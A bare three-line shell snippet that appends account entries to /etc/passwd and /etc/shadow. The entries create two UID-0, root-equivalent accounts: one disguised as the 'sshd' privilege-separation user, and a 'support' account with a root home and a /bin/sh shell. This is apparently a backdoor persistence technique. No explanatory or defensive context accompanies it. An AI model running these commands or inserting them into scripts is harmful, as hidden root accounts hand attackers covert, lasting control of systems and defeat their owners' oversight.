echo 'sshd:x:0:0:privsep:/dev/null:/sbin/nologin' >> /etc/passwd
echo 'support:x:0:0:Support:/root:/bin/sh' >> /etc/passwd
echo 'support:!:0:0:99999:7:::' >> /etc/shadow
